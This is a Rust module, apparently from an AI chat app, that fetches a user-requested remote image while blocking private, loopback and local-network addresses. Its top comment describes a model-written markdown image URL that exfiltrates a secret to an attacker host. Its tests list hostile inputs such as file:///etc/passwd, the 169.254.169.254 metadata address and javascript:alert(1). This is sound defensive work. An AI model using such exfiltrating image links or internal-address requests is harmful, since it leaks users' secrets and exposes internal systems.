//! Fetch one remote image the user asked to see.
//!
//! Markdown never loads a remote image by itself (a model-written
//! `![x](https://evil/p?d=<secret>)` would leak on render). The placeholder's click
//! comes here, so the webview's `img-src` stays closed to the internet. This is a
//! fetch the page chose the URL of, so it refuses the machine and the local
//! network, and hands back only images.

use std::net::IpAddr;
use std::time::Duration;

use base64::Engine as _;
use futures::StreamExt;
use url::{Host, Url};

/// The largest image worth holding as a `data:` URL in a chat.
const MAX_BYTES: usize = 25 * 1024 * 1024;

fn ip_is_private(ip: IpAddr) -> bool {
    match ip {
        IpAddr::V4(v4) => {
            let o = v4.octets();
            v4.is_loopback()
                || v4.is_private()
                || v4.is_link_local()
                || v4.is_broadcast()
                || v4.is_documentation()
                || v4.is_unspecified()
                || o[0] == 0
                // Carrier-grade NAT, 100.64.0.0/10.
                || (o[0] == 100 && (o[1] & 0xc0) == 0x40)
        }
        IpAddr::V6(v6) => {
            if let Some(v4) = v6.to_ipv4_mapped() {
                return ip_is_private(IpAddr::V4(v4));
            }
            let s = v6.segments();
            v6.is_loopback()
                || v6.is_unspecified()
                // fc00::/7 unique local, fe80::/10 link local.
                || (s[0] & 0xfe00) == 0xfc00
                || (s[0] & 0xffc0) == 0xfe80
        }
    }
}

fn ip_is_loopback(ip: IpAddr) -> bool {
    match ip {
        IpAddr::V4(v4) => v4.is_loopback(),
        IpAddr::V6(v6) => v6.is_loopback() || v6.to_ipv4_mapped().is_some_and(|v4| v4.is_loopback()),
    }
}

/// May this URL be fetched for the user? `allow_loopback` is for debug builds, so a
/// test can serve its own image; a release build never reaches the machine itself.
pub fn check_url(raw: &str, allow_loopback: bool) -> Result<Url, String> {
    let url = Url::parse(raw.trim()).map_err(|_| "not a web address".to_string())?;
    check_parsed(&url, allow_loopback)?;
    Ok(url)
}

fn check_parsed(url: &Url, allow_loopback: bool) -> Result<(), String> {
    if !matches!(url.scheme(), "http" | "https") {
        return Err("only web images can be loaded".into());
    }
    if !url.username().is_empty() || url.password().is_some() {
        return Err("an address with a user name in it can't be loaded".into());
    }
    let private = || Err("images on this computer or the local network can't be loaded".to_string());
    match url.host() {
        None => Err("not a web address".into()),
        Some(Host::Ipv4(ip)) => {
            let ip = IpAddr::V4(ip);
            if ip_is_private(ip) && !(allow_loopback && ip_is_loopback(ip)) {
                return private();
            }
            Ok(())
        }
        Some(Host::Ipv6(ip)) => {
            let ip = IpAddr::V6(ip);
            if ip_is_private(ip) && !(allow_loopback && ip_is_loopback(ip)) {
                return private();
            }
            Ok(())
        }
        Some(Host::Domain(d)) => {
            let d = d.trim_end_matches('.').to_ascii_lowercase();
            let local = d == "localhost"
                || d.ends_with(".localhost")
                || d.ends_with(".local")
                || d.ends_with(".internal")
                || d.ends_with(".lan")
                || !d.contains('.');
            if local && !(allow_loopback && (d == "localhost" || d.ends_with(".localhost"))) {
                return private();
            }
            Ok(())
        }
    }
}

/// A name can resolve to a private address (`evil.example` → 127.0.0.1). The name
/// is resolved here and again by the client, so a name that changes in between
/// still gets through: this stops the plain case, and a release build has nothing
/// sensitive that answers an unauthenticated image GET with an image.
async fn check_resolved(url: &Url, allow_loopback: bool) -> Result<(), String> {
    let Some(Host::Domain(d)) = url.host() else { return Ok(()) };
    let port = url.port_or_known_default().unwrap_or(443);
    let addrs = tokio::net::lookup_host((d, port)).await.map_err(|e| format!("couldn't find the host: {e}"))?;
    for addr in addrs {
        let ip = addr.ip();
        if ip_is_private(ip) && !(allow_loopback && ip_is_loopback(ip)) {
            return Err("images on this computer or the local network can't be loaded".into());
        }
    }
    Ok(())
}

/// Download `raw` and return it as a `data:` URL. Sends no credentials or referrer,
/// re-checks every redirect, and refuses anything that isn't an image.
pub async fn fetch_as_data_url(raw: &str, allow_loopback: bool) -> Result<String, String> {
    let url = check_url(raw, allow_loopback)?;
    check_resolved(&url, allow_loopback).await?;

    let policy = reqwest::redirect::Policy::custom(move |attempt| {
        if attempt.previous().len() >= 5 {
            return attempt.error("too many redirects");
        }
        if check_parsed(attempt.url(), allow_loopback).is_err() {
            return attempt.stop();
        }
        attempt.follow()
    });
    let client = reqwest::Client::builder()
        .user_agent(crate::api::user_agent())
        .connect_timeout(Duration::from_secs(10))
        .timeout(Duration::from_secs(45))
        .redirect(policy)
        .build()
        .map_err(|e| format!("couldn't start the download: {e}"))?;
    let resp = client.get(url).send().await.map_err(|e| format!("couldn't load the image: {e}"))?;
    if !resp.status().is_success() {
        return Err(format!("the server answered {}", resp.status().as_u16()));
    }
    let mime = resp
        .headers()
        .get(reqwest::header::CONTENT_TYPE)
        .and_then(|v| v.to_str().ok())
        .and_then(|v| v.split(';').next())
        .map(|v| v.trim().to_ascii_lowercase())
        .unwrap_or_default();
    if !mime.starts_with("image/") {
        return Err("that address isn't an image".into());
    }
    let mut bytes: Vec<u8> = Vec::new();
    let mut stream = resp.bytes_stream();
    while let Some(chunk) = stream.next().await {
        let chunk = chunk.map_err(|e| format!("couldn't load the image: {e}"))?;
        if bytes.len().saturating_add(chunk.len()) > MAX_BYTES {
            return Err("that image is too large to show".into());
        }
        bytes.extend_from_slice(&chunk);
    }
    Ok(format!("data:{mime};base64,{}", base64::engine::general_purpose::STANDARD.encode(&bytes)))
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn which_addresses_may_be_fetched() {
        for (url, ok) in [
            ("https://example.com/a.png", true),
            ("http://example.com/a.png", true),
            ("https://8.8.8.8/a.png", true),
            ("file:///etc/passwd", false),
            ("ftp://example.com/a.png", false),
            ("javascript:alert(1)", false),
            ("https://user@example.com/a.png", false),
            ("https://example.com:pw@evil.com/a.png", false),
            ("http://localhost/a.png", false),
            ("http://LOCALHOST./a.png", false),
            ("http://foo.localhost/a.png", false),
            ("http://intranet/a.png", false),
            ("http://printer.local/a.png", false),
            ("http://127.0.0.1/a.png", false),
            ("http://2130706433/a.png", false), // 127.0.0.1 in decimal
            ("http://0x7f.0.0.1/a.png", false),
            ("http://[::1]/a.png", false),
            ("http://[::ffff:127.0.0.1]/a.png", false),
            ("http://[::ffff:10.0.0.1]/a.png", false),
            ("http://[fe80::1]/a.png", false),
            ("http://[fd00::1]/a.png", false),
            ("http://10.0.0.1/a.png", false),
            ("http://172.16.0.1/a.png", false),
            ("http://192.168.1.1/a.png", false),
            ("http://169.254.169.254/latest/meta-data", false),
            ("http://100.64.0.1/a.png", false),
            ("http://0.0.0.0/a.png", false),
        ] {
            assert_eq!(check_url(url, false).is_ok(), ok, "{url}");
        }
    }

    #[test]
    fn debug_builds_reach_only_this_machine_beyond_the_rule() {
        assert!(check_url("http://127.0.0.1:9000/a.png", true).is_ok());
        assert!(check_url("http://localhost:9000/a.png", true).is_ok());
        assert!(check_url("http://[::1]:9000/a.png", true).is_ok());
        assert!(check_url("http://192.168.1.1/a.png", true).is_err());
        assert!(check_url("http://printer.local/a.png", true).is_err());
    }
}
